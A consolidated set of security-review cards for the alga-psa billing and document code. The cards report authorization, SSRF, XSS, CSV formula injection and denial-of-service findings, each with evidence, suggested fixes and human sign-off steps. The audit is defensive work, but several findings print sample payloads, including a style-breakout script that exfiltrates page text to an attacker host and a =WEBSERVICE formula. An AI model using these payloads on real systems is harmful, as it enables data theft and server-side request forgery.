# Source findings (verbatim)
Lossless copy of every security follow-up card this plan consolidates. Do not edit; PRD.md and features.json are the working artifacts.

---

## Source card `3dddaec2-8724-53ea-a211-5ee63ab575dd`: Security: authz in PDFGenerationService.findStoredPdf

**From the security review of https://github.com/Nine-Minds/alga-psa/pull/4072** · merge `775cf2bfaa7f` · review card `a11dc9a2-2af0-56b1-b535-890716354d97`

> An agent investigated the merged diff and the threads it suggested. Its findings are judgments with evidence, not proofs.

### Findings (1)
1. **authz** · high — `packages/billing/src/services/pdfGenerationService.ts:556-556` (`PDFGenerationService.findStoredPdf`)
   - Check: A pre-positioned document can replace the signed quote emailed to the signer
   - Fingerprint: `packages/billing/src/services/pdfGenerationService.ts#PDFGenerationService.findStoredPdf`

   **Evidence**
   The merged PR introduced the signed variant as a predictable, client-visible `-signed.pdf` document using refresh semantics (packages/billing/src/services/pdfGenerationService.ts:509-525). Before rendering, generateAndStore returns any existing issued document found by findStoredPdf (lines 354-358). That lookup proves only quote association, predictable document name, client visibility, and non-null file_id (lines 562-590); matchesRequest accepts it because the finalizer supplies no templateId (lines 599-600). An authenticated user with document create/update permissions can upload an arbitrary PDF under that name and set isClientVisible=true (packages/documents/src/actions/documentActions.ts:2547-2578,2703-2749), then associate it with the quote; createDocumentAssociations checks the user's authority over the document but performs no authorization against the target quote (lines 2345-2393). After the recipient accepts, finalize downloads the substituted file and sends it as the signed quote (packages/billing/src/services/quoteAcceptanceFinalizationService.ts:116-122,151-200). This substitution path was introduced by the merged PR.

   **Suggested fix**
   Give generated artifacts immutable, reserved provenance rather than identifying them by name. Persist a generation key containing tenant, source type/id, artifact variant, and decision ID, enforce uniqueness, and only reuse a document carrying that server-created key and the expected PDF metadata/content hash; user upload and association actions must not be able to set this provenance.
### How to work this card
1. Confirm the finding by reading the code at each fingerprint (on main, at or after the merge commit). Trace the data flow the evidence describes.
2. If it is real, fix it and add a regression test that fails without the fix.
3. If it is not, do not change code: record why on this card (a fact citing file:line) and put it to the captain.
4. During Prepare Human Review, demonstrate each finding's resolution with the relevant runtime/regression-test evidence, or its refutation with pinned code evidence. Disclose anything not established so the captain can judge it.

Acceptance: the human review guide accounts for every finding above: fixed with a behavioral regression test, or refuted with concrete code evidence. The captain reviews that evidence and approves the card; no separate AI verification is required.

---

## Source card `423954d4-a633-50dc-a159-d0d40e5421a6`: Security: secrets in templateUsesComponentPricing

**From the security review of https://github.com/Nine-Minds/alga-psa/pull/4069** · merge `90458bfcf3e2` · review card `e9daf138-9bac-555e-a2cb-5bd5961930c9`

> An agent investigated the merged diff and the threads it suggested. Its findings are judgments with evidence, not proofs.

### Findings (1)
1. **secrets** · high — `packages/billing/src/lib/invoice-template-ast/componentPricing.ts:60-60` (`templateUsesComponentPricing`)
   - Check: A one-bit pricing gate exposes component prices that the client template does not display
   - Fingerprint: `packages/billing/src/lib/invoice-template-ast/componentPricing.ts#templateUsesComponentPricing`

   **Evidence**
   PR 4069 introduced this defect. The designer permits each component-price cell to be independently mapped or cleared (packages/billing/src/components/invoice-designer/inspector/widgets/BundleComponentRowsWidget.tsx:88-141), but templateUsesComponentPricing reduces any unitPrice or total binding to one boolean (packages/billing/src/lib/invoice-template-ast/componentPricing.ts:4-21,60-61). resolveBundleLoadOptions uses that boolean to enable includeBundleComponentAmounts (packages/billing/src/actions/invoiceQueries.ts:839-859), after which attachBundleComponentAmounts loads and attaches both allocated_amount and rate for every component (packages/billing/src/models/invoice.ts:270-307). getInvoiceForRendering returns that raw map to the portal (packages/billing/src/actions/invoiceQueries.ts:863-896), while the WASM mapper similarly treats the map as permission to emit both price fields (packages/billing/src/lib/adapters/invoiceAdapters.ts:714-731). Consequently, a client assigned a total-only template can inspect the server-action response to recover hidden unit rates, and a unit-price-only template exposes hidden allocated totals. The required risk check returned accepted: [] and sameFile: [].

   **Suggested fix**
   Replace the boolean gate with an exact set of authorized component money fields. Load and emit allocated_amount only when total is bound, and rate only when unitPrice is bound. Client-facing readers must also remove the raw bundle_component_amounts map before serialization.
### How to work this card
1. Confirm the finding by reading the code at each fingerprint (on main, at or after the merge commit). Trace the data flow the evidence describes.
2. If it is real, fix it and add a regression test that fails without the fix.
3. If it is not, do not change code: record why on this card (a fact citing file:line) and put it to the captain.
4. During Prepare Human Review, demonstrate each finding's resolution with the relevant runtime/regression-test evidence, or its refutation with pinned code evidence. Disclose anything not established so the captain can judge it.

Acceptance: the human review guide accounts for every finding above: fixed with a behavioral regression test, or refuted with concrete code evidence. The captain reviews that evidence and approves the card; no separate AI verification is required.

---

## Source card `a27307c6-e46e-5548-9c65-95fda25b7728`: Security: authz in inlineDocumentImageUrls

**From the security review of https://github.com/Nine-Minds/alga-psa/pull/4234** · merge `90526c35a3fa` · review card `d6e8197e-3dd9-5f8b-a1e1-37bf9b309d68`

> An agent investigated the merged diff and the threads it suggested. Its findings are judgments with evidence, not proofs.

### Findings (1)
1. **authz** · high — `packages/billing/src/lib/invoice-template-ast/server-render.ts:96-96` (`inlineDocumentImageUrls`)
   - Check: PDF image inlining bypasses document access controls
   - Fingerprint: `packages/billing/src/lib/invoice-template-ast/server-render.ts#inlineDocumentImageUrls`

   **Evidence**
   An authenticated user with billing read/update but without access to a sensitive same-tenant document can save a quote template containing an image whose literal source is `/api/documents/view/<fileId>`, make it the default, and download a quote PDF. `renderTemplateAstHtmlDocument` passes the entire rendered HTML to `inlineDocumentImageUrls` (packages/billing/src/lib/invoice-template-ast/server-render.ts:289), which extracts file IDs and loads them through `FileStoreModel.findById` (lines 102-132), then downloads and embeds any `image/*` file up to 5 MiB (lines 136-143). That lookup enforces only tenant and deletion state (packages/storage/src/models/storage.ts:45-52), whereas the normal document route calls `getAuthorizedDocumentByFileId` and returns 403 when authorization fails (server/src/app/api/documents/view/[fileId]/route.ts:143-155). `downloadQuotePdf` returns the resulting PDF to anyone authorized to read the quote (packages/billing/src/actions/quoteActions.ts:2319-2342), exposing the protected image. The helper also scans text throughout the HTML, so a document URL placed in an editable description can be replaced with base64 file bytes; this PR makes that description visible but did not introduce the underlying whole-document inlining defect.

   **Suggested fix**
   Replace whole-HTML regex substitution with a centralized template-asset resolver that processes only image-node sources. Resolve each document reference using the requesting principal and the same document authorization policy as the view route, explicitly scope it to the tenant, and drop unauthorized or unresolved sources before rendering.
### How to work this card
1. Confirm the finding by reading the code at each fingerprint (on main, at or after the merge commit). Trace the data flow the evidence describes.
2. If it is real, fix it and add a regression test that fails without the fix.
3. If it is not, do not change code: record why on this card (a fact citing file:line) and put it to the captain.
4. During Prepare Human Review, demonstrate each finding's resolution with the relevant runtime/regression-test evidence, or its refutation with pinned code evidence. Disclose anything not established so the captain can judge it.

Acceptance: the human review guide accounts for every finding above: fixed with a behavioral regression test, or refuted with concrete code evidence. The captain reviews that evidence and approves the card; no separate AI verification is required.

---

## Source card `52ec1689-765e-59ce-9374-226ee8552634`: Security: ssrf in renderHtmlToPdf

**From the security review of https://github.com/Nine-Minds/alga-psa/pull/4164** · merge `1041f4095b4a` · review card `2805256a-ec0b-5b1a-9b20-f1981af5845b`

> An agent investigated the merged diff and the threads it suggested. Its findings are judgments with evidence, not proofs.

### Findings (1)
1. **ssrf** · high — `packages/billing/src/services/labelPdfService.ts:24-24` (`renderHtmlToPdf`)
   - Check: Custom label templates can make the label PDF renderer request internal services
   - Fingerprint: `packages/billing/src/services/labelPdfService.ts#renderHtmlToPdf`

   **Evidence**
   The merged PR did not introduce this defect; the investigation found it in the related Chromium rendering path. An authenticated internal user with billing:update can save a custom work-tag template AST (packages/billing/src/actions/documentTemplateActions.ts:102-130), and storage persists the supplied AST without restricting image URLs (packages/billing/src/lib/document-templates/storage.ts:104-130). Image-node src values accept arbitrary nonempty strings and are emitted directly as <img src> (packages/billing/src/lib/invoice-template-ast/react-renderer.tsx:107-120,786-800). The same user can select that explicit template while printing any readable label record; printLabels resolves it and sends the resulting HTML to the renderer (server/src/lib/labels/printLabels.ts:216-239,295-310). renderHtmlToPdf then calls page.setContent with unrestricted networking (packages/billing/src/services/labelPdfService.ts:18-25), and the API returns the resulting PDF (server/src/app/api/labels/pdf/route.ts:100-115). A template image pointed at a loopback, private, link-local, or cluster URL therefore causes a server-side GET and exposes renderable responses in the returned PDF.

   **Suggested fix**
   Replace this independent renderer with the same shared, network-denied HTML-to-PDF engine used for document PDFs. Disable JavaScript, abort non-inline Chromium requests, and prefetch any supported remote images only through fetchPublicBytes before converting them to data URIs.
### How to work this card
1. Confirm the finding by reading the code at each fingerprint (on main, at or after the merge commit). Trace the data flow the evidence describes.
2. If it is real, fix it and add a regression test that fails without the fix.
3. If it is not, do not change code: record why on this card (a fact citing file:line) and put it to the captain.
4. During Prepare Human Review, demonstrate each finding's resolution with the relevant runtime/regression-test evidence, or its refutation with pinned code evidence. Disclose anything not established so the captain can judge it.

Acceptance: the human review guide accounts for every finding above: fixed with a behavioral regression test, or refuted with concrete code evidence. The captain reviews that evidence and approves the card; no separate AI verification is required.

---

## Source card `bc1c5082-e539-5c84-8a3b-2834a6c492ee`: Security: ssrf in BrowserPoolService.getBrowser

**From the security review of https://github.com/Nine-Minds/alga-psa/pull/4213** · merge `c2430b5f67fd` · review card `ebfca8dd-c458-5b6b-8113-c8d51a00c84e`

> An agent investigated the merged diff and the threads it suggested. Its findings are judgments with evidence, not proofs.

### Findings (1)
1. **ssrf** · high — `packages/billing/src/services/browserPoolService.ts:21-21` (`BrowserPoolService.getBrowser`)
   - Check: PDF rendering lets authenticated users retrieve internal HTTP responses
   - Fingerprint: `packages/billing/src/services/browserPoolService.ts#BrowserPoolService.getBrowser`

   **Evidence**
   The shared Chromium pool launches with unrestricted networking and no request interception or dead proxy (packages/billing/src/services/browserPoolService.ts:21-25,47-51). An authenticated user with document create/read permissions can store a document name such as `</title><iframe src="http://internal-service/secret"></iframe><title>` through createBlockDocument, which stores document_name without validation (packages/documents/src/actions/documentBlockContentActions.ts:77-117). The PDF export route authorizes that user and invokes generateAndStore (server/src/app/api/documents/download/[fileId]/route.ts:143-185); getDocumentHtml interpolates document_name unescaped into `<title>` despite computing escapedTitle immediately above (packages/billing/src/services/pdfGenerationService.ts:1228-1238), and generatePDFBuffer loads it with page.setContent while JavaScript and networking remain enabled (packages/billing/src/services/pdfGenerationService.ts:1276-1285). Cross-origin iframe contents are printed into the returned PDF: a local reproduction using the same Chromium flags and page.setContent/page.pdf sequence served `INTERNAL-SECRET-4213` from loopback and `pdftotext` extracted `INTERNAL-SECRET-4213` and `metadata-value` from the PDF. Arbitrary HTTP image sources also reach both this sink and renderHtmlToPdf through BlockNote content and custom template image nodes, so escaping the title alone would leave blind SSRF paths. The merged PR did not introduce the defect; it only added font CSS around pdfGenerationService.ts:1240 and exposed the pre-existing rendering boundary during this investigation.

   **Suggested fix**
   Create one shared network-closed PDF page factory for generatePDFBuffer and renderHtmlToPdf. Disable JavaScript, intercept and abort every request except data:/blob:/about:, and launch Chromium behind a dead proxy without a loopback bypass; resolve permitted external images separately through the existing public-only safeFetch mechanism and inline validated image bytes. Also use escapedTitle in the title element and sanitize or disable raw HTML from Markdown so attacker-controlled data cannot introduce active document elements.
### How to work this card
1. Confirm the finding by reading the code at each fingerprint (on main, at or after the merge commit). Trace the data flow the evidence describes.
2. If it is real, fix it and add a regression test that fails without the fix.
3. If it is not, do not change code: record why on this card (a fact citing file:line) and put it to the captain.
4. During Prepare Human Review, demonstrate each finding's resolution with the relevant runtime/regression-test evidence, or its refutation with pinned code evidence. Disclose anything not established so the captain can judge it.

Acceptance: the human review guide accounts for every finding above: fixed with a behavioral regression test, or refuted with concrete code evidence. The captain reviews that evidence and approves the card; no separate AI verification is required.

---

## Source card `f4eea795-fa4f-5898-8ea2-56aa3a12ed85`: Security: xss in styleDeclarationToCss

**From the security review of https://github.com/Nine-Minds/alga-psa/pull/3887** · merge `38d515007f55` · review card `6bf7275e-705c-5705-b31d-9a34f748d060`

> An agent investigated the merged diff and the threads it suggested. Its findings are judgments with evidence, not proofs.

### Findings (1)
1. **xss** · high — `packages/billing/src/lib/invoice-template-ast/react-renderer.tsx:142-142` (`styleDeclarationToCss`)
   - Check: Raw template style values can escape the style block and execute stored script
   - Fingerprint: `packages/billing/src/lib/invoice-template-ast/react-renderer.tsx#styleDeclarationToCss`

   **Evidence**
   A tenant user with `billing:update` can save a caller-supplied document-template AST; `saveDocumentTemplate` checks only that an AST exists and persists it without invoking the available AST validator (`packages/billing/src/actions/documentTemplateActions.ts:102-130`, `packages/billing/src/lib/document-templates/storage.ts:104-130`). Even the schema permits unrestricted strings for properties such as `fontFamily` (`packages/billing/src/lib/invoice-template-ast/schema.ts:50-94`). `styleDeclarationToCss` concatenates those values verbatim into CSS (`packages/billing/src/lib/invoice-template-ast/react-renderer.tsx:142-148`), and `renderTemplateAstHtmlDocument` interpolates the resulting CSS directly between literal `<style>` tags (`packages/billing/src/lib/invoice-template-ast/server-render.ts:271-285`). A value such as `sans-serif;}</style><script>/* payload */</script><style>` therefore becomes executable HTML. When another billing reader previews the stored template, `PreviewSheetFrame` loads the document through an unsandboxed `srcDoc` iframe (`packages/billing/src/components/invoice-designer/preview/PreviewSheetFrame.tsx:106-116`), so the script runs in the application's origin and can act with the victim's session. A parser proof using the exact concatenation produced `{"scripts":1,"executed":42}`. The same injected markup also executes in the unsandboxed Puppeteer PDF renderer. PR #3887 did not introduce this; the invoice-template documentation led to the pre-existing shared renderer. The required risk check returned `accepted: []` and `sameFile: []`.

   **Suggested fix**
   Treat the AST as a strictly interpreted language: validate every saved and previewed AST, parse each supported CSS property with a property-specific grammar, and serialize values with an HTML-safe CSS serializer that cannot emit `<` or terminate a style element. Avoid concatenating generated CSS into an HTML string. Independently render previews in a sandboxed iframe without `allow-scripts` and apply a restrictive CSP; apply the same safe document builder to PDF generation.
### How to work this card
1. Confirm the finding by reading the code at each fingerprint (on main, at or after the merge commit). Trace the data flow the evidence describes.
2. If it is real, fix it and add a regression test that fails without the fix.
3. If it is not, do not change code: record why on this card (a fact citing file:line) and put it to the captain.
4. During Prepare Human Review, demonstrate each finding's resolution with the relevant runtime/regression-test evidence, or its refutation with pinned code evidence. Disclose anything not established so the captain can judge it.

Acceptance: the human review guide accounts for every finding above: fixed with a behavioral regression test, or refuted with concrete code evidence. The captain reviews that evidence and approves the card; no separate AI verification is required.

---

## Source card `8533fd2c-5047-5e44-95c7-4d803269ed44`: Security: xss in PDFGenerationService.getDocumentHtml

**From the security review of https://github.com/Nine-Minds/alga-psa/pull/4206** · merge `6c1f91bcf056` · review card `41054ab2-73a7-5a97-b51b-575332acea8f`

> An agent investigated the merged diff and the threads it suggested. Its findings are judgments with evidence, not proofs.

### Findings (1)
1. **xss** · high — `packages/billing/src/services/pdfGenerationService.ts:1237-1237` (`PDFGenerationService.getDocumentHtml`)
   - Check: Document names and Markdown execute attacker-controlled script during PDF export
   - Fingerprint: `packages/billing/src/services/pdfGenerationService.ts#PDFGenerationService.getDocumentHtml`

   **Evidence**
   Authenticated users with document creation permission can store an arbitrary document name and content through `packages/documents/src/actions/documentBlockContentActions.ts:76-117`. During PDF export, `getDocumentHtml` converts Markdown with `marked` without sanitizing the resulting HTML (`packages/billing/src/services/pdfGenerationService.ts:1206-1215`). Although it computes an escaped title for the visible heading (`pdfGenerationService.ts:1227-1230,1256`), it interpolates the raw `document.document_name` inside the HTML `<title>` element (`pdfGenerationService.ts:1237`). A name such as `</title><script>fetch('http://internal-service/...')</script><title>` therefore produces executable script even when the document body is otherwise safe; raw script in Markdown provides a second path. `generatePDFBuffer` loads this HTML with Puppeteer's `page.setContent` while JavaScript remains enabled and without an outbound-request policy (`pdfGenerationService.ts:1273-1289`). A user who creates a document and requests its authorized PDF export can consequently execute JavaScript in the server-side browser and make requests from the server's network context. The merged PR did not introduce this defect; review of the PDF rendering pipeline touched by the PR exposed it. The required risk check returned no accepted or same-file risk entry.

   **Suggested fix**
   Build document PDFs through a shared safe-HTML renderer that escapes every metadata field and sanitizes Markdown output against an explicit formatting allowlist. Before loading generated HTML, disable JavaScript and install request interception that rejects all non-approved resources, so a missed escaping defect cannot become server-side browser execution.
### How to work this card
1. Confirm the finding by reading the code at each fingerprint (on main, at or after the merge commit). Trace the data flow the evidence describes.
2. If it is real, fix it and add a regression test that fails without the fix.
3. If it is not, do not change code: record why on this card (a fact citing file:line) and put it to the captain.
4. During Prepare Human Review, demonstrate each finding's resolution with the relevant runtime/regression-test evidence, or its refutation with pinned code evidence. Disclose anything not established so the captain can judge it.

Acceptance: the human review guide accounts for every finding above: fixed with a behavioral regression test, or refuted with concrete code evidence. The captain reviews that evidence and approves the card; no separate AI verification is required.

---

## Source card `8cfb65f7-f70b-50b6-84dc-762b51bbac9e`: Security: 2 findings in react-renderer.tsx

**From the security review of https://github.com/Nine-Minds/alga-psa/pull/3704** · merge `7de3cfc1cb38` · review card `6e73eea1-7e30-5bda-9ad9-de1f1c96ee96`

> An agent investigated the merged diff and the threads it suggested. Its findings are judgments with evidence, not proofs.

### Findings (2)
1. **ssrf** · high — `packages/billing/src/lib/invoice-template-ast/react-renderer.tsx:107-107` (`normalizeImageSrc`)
   - Check: Invoice template images let template authors issue requests from the PDF worker
   - Fingerprint: `packages/billing/src/lib/invoice-template-ast/react-renderer.tsx#normalizeImageSrc`

   **Evidence**
   This is a pre-existing defect found elsewhere, not introduced by PR 3704. An authenticated user with billing:update can submit a templateAst to saveInvoiceTemplate, which persists it after checking only that it exists (packages/billing/src/actions/invoiceTemplates.ts:268-325). The AST schema permits any literal string as an image source (packages/billing/src/lib/invoice-template-ast/schema.ts:142-147 and :493-500); normalizeImageSrc returns every non-empty URL unchanged, and renderNode places it directly in an img src (packages/billing/src/lib/invoice-template-ast/react-renderer.tsx:107-119 and :787-801). Invoice PDF generation interpolates that markup into a document and calls page.setContent without request interception (packages/billing/src/lib/invoice-template-ast/server-render.ts:251-289; packages/billing/src/services/pdfGenerationService.ts:1273-1279; packages/billing/src/services/browserPoolService.ts:21-25). The attacker can make the template the tenant/client default and use a normal PDF render to send GET requests to loopback, private-network, or cloud-metadata endpoints; a local probe using the production-equivalent Chromium configuration confirmed that an arbitrary http://127.0.0.1 URL was requested.

   **Suggested fix**
   At the AST/render boundary, restrict image sources to inlined tenant-owned document images and validated data:image payloads. If remote images must remain supported, fetch them through a dedicated SSRF-safe resolver that permits only HTTP(S), resolves and rejects loopback/private/link-local addresses on every redirect, enforces size and image MIME limits, and returns a data URI. Also intercept PDF-browser requests and deny all remaining network destinations.
2. **xss** · high — `packages/billing/src/lib/invoice-template-ast/react-renderer.tsx:142-142` (`buildAstCss`)
   - Check: Template CSS values escape the style element and execute JavaScript in the PDF worker
   - Fingerprint: `packages/billing/src/lib/invoice-template-ast/react-renderer.tsx#buildAstCss`

   **Evidence**
   This is a pre-existing defect found elsewhere, not introduced by PR 3704. The template schema accepts unrestricted strings for CSS properties and token values (packages/billing/src/lib/invoice-template-ast/schema.ts:50-94 and :575-580). styleDeclarationToCss and buildAstCss concatenate those strings without HTML-context escaping (packages/billing/src/lib/invoice-template-ast/react-renderer.tsx:142-147 and :467-486), after which renderTemplateAstHtmlDocument inserts the generated CSS verbatim inside a style element (packages/billing/src/lib/invoice-template-ast/server-render.ts:271-285). A billing:update user can save a class value such as `red;}</style><script>addEventListener('DOMContentLoaded',()=>new Image().src='https://attacker/?d='+encodeURIComponent(document.body.innerText))</script><style>`, then assign the template so another user or billing job generates an invoice PDF. Chromium executes the script during page.setContent (packages/billing/src/services/pdfGenerationService.ts:1273-1279), allowing exfiltration of the rendered invoice DOM and arbitrary requests from the server network; a local probe confirmed that this style-breakout payload executed and issued its scripted request.

   **Suggested fix**
   Serialize template CSS with property-specific validators and encode every `<` occurring in generated stylesheet data as a CSS escape before embedding it in HTML. Reject values containing stylesheet/HTML structural delimiters that are not valid for the selected property, apply the same policy to style tokens, and add a restrictive CSP plus PDF-browser network interception as secondary containment.
### How to work this card
1. Confirm the finding by reading the code at each fingerprint (on main, at or after the merge commit). Trace the data flow the evidence describes.
2. If it is real, fix it and add a regression test that fails without the fix.
3. If it is not, do not change code: record why on this card (a fact citing file:line) and put it to the captain.

Acceptance: the human review guide accounts for every security finding: fixed with a behavioral regression test, or refuted with concrete code evidence. The captain reviews that evidence and approves the card; no separate AI verification is required.

---

## Source card `e62ae88f-2c01-5ce2-8b9d-118ee7ff4eac`: Security: injection in toCsv

**From the security review of https://github.com/Nine-Minds/alga-psa/pull/4016** · merge `a1159f3256c8` · review card `c8656d68-611d-5e66-aa56-e7ef79beab9e`

> An agent investigated the merged diff and the threads it suggested. Its findings are judgments with evidence, not proofs.

### Findings (1)
1. **injection** · medium — `packages/billing/src/components/billing-dashboard/reports/SpendByBillingProfileReport.tsx:78-78` (`toCsv`)
   - Check: Stored spreadsheet-formula injection in billing-profile spend exports
   - Fingerprint: `packages/billing/src/components/billing-dashboard/reports/SpendByBillingProfileReport.tsx#toCsv`

   **Evidence**
   An MSP user with client:update can create or rename a billing profile to a formula such as =WEBSERVICE("https://attacker.example/collect") because createClientBillingProfile and renameClientBillingProfile persist the trimmed name without rejecting spreadsheet formula prefixes (packages/clients/src/actions/clientBillingProfileActions.ts:177-209 and 219-243). The default PSA Project Manager role has client:update, while Admin, Finance, and Manager roles have billing_profile_report:read (server/migrations/utils/permissions/catalog.cjs:103 and 121), creating a lower-privilege-to-report-reader path. fetchSpendRows returns the stored name as profileName (packages/billing/src/actions/billingProfileReportActions.ts:113-145), and handleExport places it directly into the CSV (packages/billing/src/components/billing-dashboard/reports/SpendByBillingProfileReport.tsx:164-192). toCsv only quotes commas, quotes, and newlines and does not neutralize leading =, +, -, or @ (lines 78-81), so a spreadsheet application can evaluate the attacker's formula when a report reader downloads and opens the file. PR #4016 did not introduce this defect—it changed only docs/accounting-integration-overview.md; the investigation found it elsewhere while following accounting/export data flows. The required risk check returned accepted: [] and sameFile: [].

   **Suggested fix**
   Route this report through a shared formula-safe CSV serializer. Treat profileName and other text columns as text by prefixing cells beginning with =, +, -, @, tab, or carriage return with an apostrophe, while preserving explicitly declared numeric columns. Add a behavioral test that exports a formula-prefixed profile name and verifies the generated cell is inert.
### How to work this card
1. Confirm the finding by reading the code at each fingerprint (on main, at or after the merge commit). Trace the data flow the evidence describes.
2. If it is real, fix it and add a regression test that fails without the fix.
3. If it is not, do not change code: record why on this card (a fact citing file:line) and put it to the captain.

Acceptance: the human review guide accounts for every security finding: fixed with a behavioral regression test, or refuted with concrete code evidence. The captain reviews that evidence and approves the card; no separate AI verification is required.

---

## Source card `30627fe2-2855-5bae-b3d3-554cc5bedcd6`: Security: dos in resolveRemoteAssets

**From the security review of https://github.com/Nine-Minds/alga-psa/pull/4186** · merge `6b4bc5ff696c` · review card `d42ada42-330e-50ad-a54f-5f180fc35417`

> An agent investigated the merged diff and the threads it suggested. Its findings are judgments with evidence, not proofs.

### Findings (1)
1. **dos** · high — `packages/core/src/lib/rendering/isolatedRendering.ts:124-124` (`resolveRemoteAssets`)
   - Check: Unbounded aggregate image inlining lets a document editor exhaust server memory
   - Fingerprint: `packages/core/src/lib/rendering/isolatedRendering.ts#resolveRemoteAssets`

   **Evidence**
   A user with `document:update` can store arbitrary document content without a content or resource-count limit (`packages/documents/src/actions/documentContentActions.ts:108-151`). PR 4186 added `prepareHtmlForIsolatedRendering` to billing PDF generation (`packages/billing/src/services/pdfGenerationService.ts:1377-1379`). `resolveRemoteAssets` walks every distinct `<img src>` and awaits a fetch for each one without a render-wide count, byte budget, or deadline (`packages/core/src/lib/rendering/isolatedRendering.ts:44-58,115-155`). Each individual `fetchPublicBytes` response may contain 5 MiB and is converted into a roughly 6.7 MiB base64 string (`packages/core/src/lib/net/safeFetch.ts:24-26,265-320`). A small Markdown document containing hundreds of unique URLs on an attacker-controlled public host can therefore make the Node process retain gigabytes of inlined data before Chromium is acquired, causing process-wide out-of-memory termination; alternatively, hundreds of slow URLs multiply the per-asset five-second timeout because resolution is sequential. PR 4186 introduced this exposure into the billing PDF path, although the helper's per-resource behavior originated in the document-preview renderer.

   **Suggested fix**
   Introduce a render-scoped asset resolver with a maximum asset count, aggregate downloaded-byte and encoded-byte budgets, and one total deadline/abort signal shared by every fetch. Charge bytes against the budget before base64 encoding and stop resolving further assets once any limit is reached, replacing remaining resources with placeholders.
### How to work this card
1. Confirm the finding by reading the code at each fingerprint (on main, at or after the merge commit). Trace the data flow the evidence describes.
2. If it is real, fix it and add a regression test that fails without the fix.
3. If it is not, do not change code: record why on this card (a fact citing file:line) and put it to the captain.
4. During Prepare Human Review, demonstrate each finding's resolution with the relevant runtime/regression-test evidence, or its refutation with pinned code evidence. Disclose anything not established so the captain can judge it.

Acceptance: the human review guide accounts for every finding above: fixed with a behavioral regression test, or refuted with concrete code evidence. The captain reviews that evidence and approves the card; no separate AI verification is required.

---

## Source card `08913ff7-33a4-53a1-8867-5a27bf6fae22`: Security: dos in renderHtmlToPng

**From the security review of https://github.com/Nine-Minds/alga-psa/pull/4110** · merge `a0cd74a7aa72` · review card `8f4a353c-9d2d-5c05-9f58-84856da64a66`

> An agent investigated the merged diff and the threads it suggested. Its findings are judgments with evidence, not proofs.

### Findings (1)
1. **dos** · high — `packages/documents/src/lib/renderHtmlToPng.ts:265-265` (`renderHtmlToPng`)
   - Check: Asset-resolution timeout leaves attacker-controlled fetch pipelines running
   - Fingerprint: `packages/documents/src/lib/renderHtmlToPng.ts#renderHtmlToPng`

   **Evidence**
   The merged PR introduced this defect. `withTimeout` is only a `Promise.race` and never cancels its input at packages/documents/src/lib/renderHtmlToPng.ts:53-65. `renderHtmlToPng` times out asset resolution after six seconds and returns a fallback at lines 258-266 and 304-306, but `resolveRemoteAssets` continues sequentially through every image at lines 207-231. Each unique URL starts another `fetchPublicBytes` operation and base64 allocation at lines 89-103; the fetcher only imposes per-asset limits of five seconds and 5 MiB at packages/core/src/lib/net/safeFetch.ts:24-26 and 265-325, with no aggregate or image-count budget. `updateBlockContent` accepts arbitrary block data and invalidates the preview cache at packages/documents/src/actions/documentBlockContentActions.ts:267-318, while packages/formatting/src/blocknoteUtils.ts:868-885 converts every supplied HTTP image block into an `<img>`. An authenticated document editor can save thousands of unique slow image URLs and request the preview; the request returns after six seconds, but the fetch chain continues for minutes or hours. Repeated edit/invalidate cycles create concurrent orphaned chains that exhaust sockets, bandwidth, and memory. The risk check returned no accepted or same-file entries.

   **Suggested fix**
   Make the renderer cooperatively cancellable: create one AbortSignal for the render, pass it through asset traversal into `fetchPublicBytes`, check it between assets, and abort and await resolution before returning. Enforce renderer-wide asset-count and aggregate-byte budgets, and deduplicate in-flight preview generation per tenant and document.
### How to work this card
1. Confirm the finding by reading the code at each fingerprint (on main, at or after the merge commit). Trace the data flow the evidence describes.
2. If it is real, fix it and add a regression test that fails without the fix.
3. If it is not, do not change code: record why on this card (a fact citing file:line) and put it to the captain.
4. During Prepare Human Review, demonstrate each finding's resolution with the relevant runtime/regression-test evidence, or its refutation with pinned code evidence. Disclose anything not established so the captain can judge it.

Acceptance: the human review guide accounts for every finding above: fixed with a behavioral regression test, or refuted with concrete code evidence. The captain reviews that evidence and approves the card; no separate AI verification is required.
